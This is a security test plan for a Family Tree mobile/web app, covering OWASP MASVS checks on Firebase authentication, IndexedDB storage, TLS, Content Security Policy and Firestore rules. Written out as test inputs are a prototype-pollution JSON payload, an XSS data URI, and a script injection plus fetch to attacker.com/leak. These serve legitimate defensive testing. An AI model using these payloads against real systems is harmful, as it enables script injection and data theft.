# Security Test Cases — Family Tree Application

**Standard Reference:** OWASP Mobile Application Security Verification Standard (MASVS)  
**Target:** [`FamilyTree/app`](app/)  

---

## 1. Authentication & Session Management (MASVS-AUTH)

### TC-AUTH-001: Firebase Authentication State Persistence & Tampering
* **Category:** Authentication
* **Objective:** Verify that client-side tampering of auth tokens cannot bypass Firestore data isolation.
* **Pre-conditions:** User A and User B accounts created in Firebase.
* **Steps:**
  1. Log in as User A (`uid_A`) and capture the IndexedDB / localStorage session tokens.
  2. In browser DevTools / ADB console, manually alter the local state or context to spoof `uid_B`.
  3. Attempt to invoke `downloadFromCloud(uid_B)` or write to `/users/uid_B/trees`.
* **Expected Result:** Firestore rejects requests with `FirebaseError: Missing or insufficient permissions.` (PASS).

### TC-AUTH-002: Phone Recaptcha & OTP Verification Bypass
* **Category:** Authentication
* **Objective:** Test if OTP confirmation can be bypassed with arbitrary SMS verification codes.
* **Steps:**
  1. Trigger Phone Auth flow with a valid phone number.
  2. Intercept the `confirmResult.confirm(otpCode)` call and submit dummy codes (`000000`, `123456`, `null`).
* **Expected Result:** Firebase Auth rejects invalid OTP codes with `auth/invalid-verification-code`.

---

## 2. Data Storage & Privacy (MASVS-STORAGE)

### TC-STOR-001: Plaintext Database Extraction on Rooted Devices
* **Category:** Local Data Storage
* **Objective:** Verify exposure level of IndexedDB records.
* **Steps:**
  1. Populate a family tree with sample sensitive PII (names, dates, phones, private notes).
  2. Access the storage directory via Chrome DevTools Application tab or ADB: `/data/data/.../databases/`.
  3. Inspect `family-tree-db` object stores (`persons`, `relationships`).
* **Expected Result:** Data is currently visible in plaintext (Fails MASVS-STORAGE-1 requirement until field encryption is activated).

### TC-STOR-002: Malformed Backup JSON Injection
* **Category:** Input Validation / Deserialization
* **Objective:** Test application behavior when importing crafted or corrupted backup payloads.
* **Test Payloads:**
  * Payload A: `{"trees": [{"__proto__": {"polluted": true}}], "persons": []}`
  * Payload B: `{"version": "invalid", "persons": [{"id": 12345, "firstName": null}]}`
  * Payload C: `{"trees": [], "persons": [{"id": "x", "photo": "data:text/html,<script>alert(1)</script>"}]}`
* **Steps:**
  1. Save payload as `backup.json`.
  2. Navigate to Settings -> Import Backup and select the file.
* **Expected Result:** The app must reject the file with a schema validation error and perform zero write operations to IndexedDB.

---

## 3. Network & Transport Security (MASVS-NETWORK)

### TC-NET-001: Cleartext Traffic & Mixed Content
* **Category:** Network Security
* **Objective:** Ensure all outbound requests strictly use HTTPS/WSS.
* **Steps:**
  1. Inspect network traffic log in DevTools / Burp Suite proxy.
  2. Check all calls to `googleapis.com`, `firebaseio.com`, and font/asset CDNs.
* **Expected Result:** 100% of network traffic travels over TLS 1.3 / HTTPS. Zero plaintext HTTP connections allowed.

### TC-NET-002: Content Security Policy Verification
* **Category:** Platform Security
* **Objective:** Verify that script injection or unauthorized domain requests are blocked by CSP.
* **Steps:**
  1. Inject `<script src="https://attacker.com/malicious.js"></script>` into DOM.
  2. Attempt to `fetch('https://attacker.com/leak')`.
* **Expected Result:** Browser console reports CSP violation: `Refused to load script / connect because it violates Content Security Policy.`

---

## 4. Cloud Firestore Security Rules (MASVS-AUTH / BOLA)

### TC-RULE-001: Cross-User Collection Access (IDOR/BOLA)
* **Category:** Authorization
* **Objective:** Verify that User A cannot read or write User B's family trees.
* **Steps:**
  1. Authenticate as User A.
  2. Direct query via Firestore SDK: `getDocs(collection(db, 'users', 'USER_B_UID', 'trees'))`.
* **Expected Result:** Query is blocked with `permission-denied`.

### TC-RULE-002: Arbitrary Document & Oversized Attribute Spam
* **Category:** Authorization / Resource Exhaustion
* **Objective:** Test whether authenticated users can create arbitrary subcollections or mega-payloads.
* **Steps:**
  1. Authenticate as User A.
  2. Attempt write: `setDoc(doc(db, 'users', uid_A, 'unauthorized_subcol', 'doc1'), { data: 'X'.repeat(5000000) })`.
* **Expected Result:** With hardened schema rules in place, write must be rejected.
